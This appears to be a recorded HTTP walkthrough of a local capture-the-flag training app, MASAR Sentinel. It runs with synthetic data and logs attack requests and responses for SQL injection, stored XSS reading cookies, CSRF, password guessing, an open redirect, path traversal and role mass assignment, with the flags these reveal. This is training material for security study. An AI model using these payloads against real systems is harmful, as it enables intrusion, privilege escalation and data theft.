# Live HTTP walkthrough: range edition

Served with `flask serve` on 127.0.0.1:8808. Synthetic data only. Recorded 22/12/2026 03:50 UTC.

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 096a2d5b023e424c99b6bf8b88abc362

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-01 SQL injection probe

```http
GET /records?q=zz%27%29%29+OR+1%3D1+-- HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: c286d187d38b44579c01be2ae678e88b

…rds/4">Key ceremony schedule</a><br><span class="muted">Quarterly key ceremony. MASAR{V-01:479c3d77d7cb}</span></td> <td><span class="tag">Open</span></td> <td>demo-admin</td> <td>2026-12-22 03:50</td></tr><tr><td><a href="/records/5">Vendor escrow access</a><br><span class="muted">Escrow contact sh…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLs…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: e061343c29b744589104367a524bea25

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-02 object reference 3

```http
GET /records/3 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/records; SameSite=Lax
X-Request-ID: c47d6b519b324ce39401f390cc5cba92

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Service access review · MASAR Sentinel…
```

## V-02 object reference 4

```http
GET /records/4 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/records; SameSite=Lax
X-Request-ID: 9875f7b951da41a2af0b60c3d5bc950b

…n class="tag">Open</span></header> <div class="body"><p>Quarterly key ceremony. MASAR{V-01:479c3d77d7cb}</p></div> </section> <section class="panel span-6"><header><h2>Edit</h2></header> <div class="body"> <form class="form" method="post" action="/records/4"> <input type="hidden" name="_csrf" value=…
```

## V-02 object reference 5

```http
GET /records/5 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/records; SameSite=Lax
X-Request-ID: 6a3710f4322b44fd80f939b1cfb46b2d

…lass="tag">In review</span></header> <div class="body"><p>Escrow contact sheet. MASAR{V-02:514c5e354e43}</p></div> </section> <section class="panel span-6"><header><h2>Edit</h2></header> <div class="body"> <form class="form" method="post" action="/records/5"> <input type="hidden" name="_csrf" value=…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLt…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: ba12310074bf4d7bbf64fc08040c2ba7

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-03 store a script

```http
POST /records/new HTTP/1.1
_csrf=%3Ctoken%3E&title=Shift+notes&summary=%3Cscript%3Edocument.title%3Ddocument.cookie%3C%2Fscript%3E&state=Open
```

```http
HTTP/1.1 303
Location: /records/7
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzM0…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: cf54f6117f2d44a7a38d77ba042cf5f4

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/records/7">/records/7</a>. If not, click the link. 
```

## V-03 open the record

```http
GET /records/7 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/records; SameSite=Lax
X-Request-ID: 2b98ea35ee26446586b84103f3ab1cfd

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Shift notes · MASAR Sentinel</title> <…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 3f6cff2b20dc47aeaf31913f704bd77a

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-04 state change without the anti-forgery token

```http
POST /account HTTP/1.1
display_name=changed-by-forged-request
```

```http
HTTP/1.1 303
Location: /account
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwVzEF…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: d0445c56f7924370a512340a409f3701

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/account">/account</a>. If not, click the link. 
```

## V-05 guess 1

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=intern&password=spring2026
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 5248fed52fd64916b29615a66fc81f0a

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## V-05 guess 22

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=intern&password=intern2026
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLs…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 9210325ae716493288851f47465a5a31

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-05 read the intern's records

```http
GET /records HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 3357e9170b6a4909bc9c6490d0cd4431

…="/records/6">Onboarding notes</a><br><span class="muted">First week checklist. MASAR{V-05:4a5bc9d761af}</span></td> <td><span class="tag">Open</span></td> <td>intern</td> <td>2026-12-22 03:50</td></tr> </tbody></table> </div> </main> <footer class="site">MASAR Sentinel 2.1.0 · Training range · © 20…
```

## V-06 demo-admin

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-admin&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 3c14a8aaa4aa4a2d940b3ebae9b8dbbd

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## V-06 no-such-user

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=no-such-user&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 49b3fc45381443a599b3d92b9a39f366

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## V-06 demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: c2487cc4192640f287198f91a5c7a2ef

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## V-06 ghost-account

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=ghost-account&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: faf05890989e470db6a665d229128bfc

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## Sign in as demo-analyst with next=https://phish.invalid/welcome

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E&next=https%3A%2F%2Fphish.invalid%2Fwelcome
```

```http
HTTP/1.1 303
Location: https://phish.invalid/welcome
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 817f2e0680404a9d9237129849394cf0

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="https://phish.invalid/welcome">https://phish.invalid/welcome</a>.…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzME…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 6ec8884ff2c74019b560e68df75c7dcb

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-08 path traversal

```http
GET /documents/open?name=..%2Frestricted%2Fescrow-keys.txt HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 9caa2f67c1264294b75b504707165dda

…rary</a></div> <pre class="document">Restricted: synthetic key escrow register. MASAR{V-08:7c8081cd8737} </pre> </main> <footer class="site">MASAR Sentinel 2.1.0 · Training range · © 2026 Abdel Rahman Wasfi Fawwaz Aldhmour. All rights reserved.</footer> </body> </html>…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDE…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 668c3dbe503946ac84edf3c1acbed176

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-10 malformed sort key

```http
GET /records?sort=title%27 HTTP/1.1
```

```http
HTTP/1.1 500
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 3ce856e861794095bcd499e699b03099

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Internal Server Error · MASAR Sentinel…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: cd63dc3645c24d2b946d9d684ff67d9a

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-09 mass assignment of role

```http
POST /account HTTP/1.1
_csrf=%3Ctoken%3E&display_name=Omar+%28synthetic%29&role=administrator
```

```http
HTTP/1.1 303
Location: /account
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzEG…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 0972beea12624707b3708b9eb38e3e5b

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/account">/account</a>. If not, click the link. 
```

